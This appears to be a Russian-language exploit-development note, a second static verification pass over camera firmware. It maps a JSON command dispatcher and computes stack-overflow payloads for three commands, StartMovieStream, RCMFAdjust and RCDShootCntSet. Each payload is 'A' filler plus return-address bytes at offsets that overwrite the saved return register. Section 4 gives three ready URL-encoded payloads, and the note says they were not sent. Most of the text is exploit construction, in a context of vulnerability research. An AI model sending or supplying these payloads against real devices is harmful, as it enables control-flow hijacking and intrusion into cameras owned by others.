# REA-проход 2: payload'ы трёх примитивов — верификация (task-115)

Дата: 2026-10-25, Europe/Belgrade. Второй проход `task-115` (task-111 не открывался). Read-only, статика. **[Проверено на камере: нет; ViewSize — чужой live-тест как positive control.]**

Evidence: [rea-turn20-payloads-x-second-pass.json](../evidence/rea-turn20-payloads-x-second-pass.json); проход 1: [rea-turn20-payloads-x-first-pass.json](../evidence/rea-turn20-payloads-x-first-pass.json).

## 1. Байтовое подтверждение имён/диспетчера

`[Статически]` `"command"` = inline `0x156978` (`63 6f 6d 6d 61 6e 64`), длина 7; диспетчер: `0x1567ec: cmpeq r2,#7`, затем `strcmp 0x1900c0` (target `0x156978`), значение — следующий entry (`0x1568b0` читает `[sl,#0x10]`). Таблица `0x6b86ac`: idx31 `StartMovieStream`/`0x155f88`, idx36 `RCMFAdjust`/`0x1562a0`, idx37 `RCDShootCntSet`/`0x156378`.

`[Статически]` Поле `r2` = длина ключа: `command` 7, `path` 4 (`0x155fd0`), `ViewSize` 8 (`0x15602c`), `FrameRate` 9 (`0x156058`), `Operation` 9 (`0x156a2c`), `Cnt` 3 (`0x1563a0`). Getter `0x156c0c`: `r0=[r1+0x14], r1=[r1+0x18]`, `r1 = entries_base + idx*16` ⇒ value — следующий entry.

## 2. Независимый пересчёт payload'ов

`[Статически]` Построены JSON-строки заново, проверены длина value после URL-декодирования, позиции адресных байтов, отсутствие `0x00/0x22/0x5c`, длина URL-encoded формы:

| примитив | JSON len | value len | filler | addr offsets | URL-enc len |
|---|---|---|---|---|---|
| StartMovieStream/ViewSize | 106 | 35 | 32 | 32,33,34 | 142 |
| RCMFAdjust/Operation | 70 | 31 | 28 | 28,29,30 | 90 |
| RCDShootCntSet/Cnt | 63 | 26 | 23 | 23,24,25 | 83 |

Адрес `0x00232748` = `48 27 23`; в value нет ни одного из `0x00/0x22/0x5c`. В URL: `H%27%23` (как в live ViewSize); байты >`0x7f` (если брать `0x2334d4`/`0x2334f4`) — через `%D4`/`%F4`.

## 3. Ответы (a)–(e)

* **(a)** `[Статически]` длины 35/31/26 достижимы строками `(32/28/23)×'A' + 3 байта`; запрещённых байтов нет.
* **(b)** `[Статически]` позиции подтверждены: SMS `[32..34]` (dest `sp+4`, `lr@sp+0x24`, rel 32), RCMF `[28..30]` (dest `sp+0`, `lr@sp+0x1c`, rel 28), RCD `[23..25]` (dest `sp+1`, `lr@sp+0x18`, rel 23).
* **(c)** `[Статически]` `'A'=0x41` — обычный JSON-символ; ломать нечего; live ViewSize набран 32×A.
* **(d)** `[Статически]` доп. пары добавляют entries, но handler ищет ключ по (len, strcmp) и берёт следующий entry; выбранное value не меняется, порядок прочих пар не важен; `command` первым — как в live-шаблоне. Для SMS обязательны `path`/`ViewSize`/`FrameRate`.
* **(e)** `[Статически]` все строки совпадают с искомыми: `command` (`0x156978`), `StartMovieStream`/`RCMFAdjust`/`RCDShootCntSet` (таблица `0x6b86ac`), `path` (`0x1553f8`), `ViewSize` (`0x1561d8`), `FrameRate` (`0x1561e4`), `Operation` (`0x1564e4`), `Cnt` (rodata `0x6b840f`).

## 4. Готовые URL-encoded payload'ы

```
data={%22command%22:%22StartMovieStream%22,%22path%22:%22x%22,%22ViewSize%22:%22AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAH%27%23%22,%22FrameRate%22:%221%22}
data={%22command%22:%22RCMFAdjust%22,%22Operation%22:%22AAAAAAAAAAAAAAAAAAAAAAAAAAAAH%27%23%22}
data={%22command%22:%22RCDShootCntSet%22,%22Cnt%22:%22AAAAAAAAAAAAAAAAAAAAAAAH%27%23%22}
```

`[Статически]` После URL-декодирования это ровно JSON из прохода 1; `%27`→`'`, `%23`→`#`; длина data 142/90/83 Б ≪ 4095.

## 5. Границы

* `[Статически]` RCMF/RCD payload'ы не live; positive control только ViewSize.
* `[ГИПОТЕЗА]` Модель entries (поле-длина и value=next) выведена из 6 проверок `r2==len(key)` + смещений getter'а; полной структуры нет.
* `[Статически]` Наличие обязательных ключей SMS (`path`/`ViewSize`/`FrameRate`) — из live-теста (404 без них); для RCMF/RCD обязательность других ключей не проверялась.
* `[Проверено на камере: нет]` Наши payload'ы не отправлялись.

## 6. Критика

1. `[Статически]` «value = следующий entry» подтверждено диспетчером (command) и getter-смещениями; для RCMF/RCD отдельного live нет.
2. `[ГИПОТЕЗА]` Доп. поля и порядок — по коду; запрос с `x`/`y` не гонялся.
3. `[Статически]` Из четырёх адресов live-подтверждён только `0x232748`; остальные фильтрованы статически.
4. `[Проверено на камере: нет]` Все payload'ы — только статика.
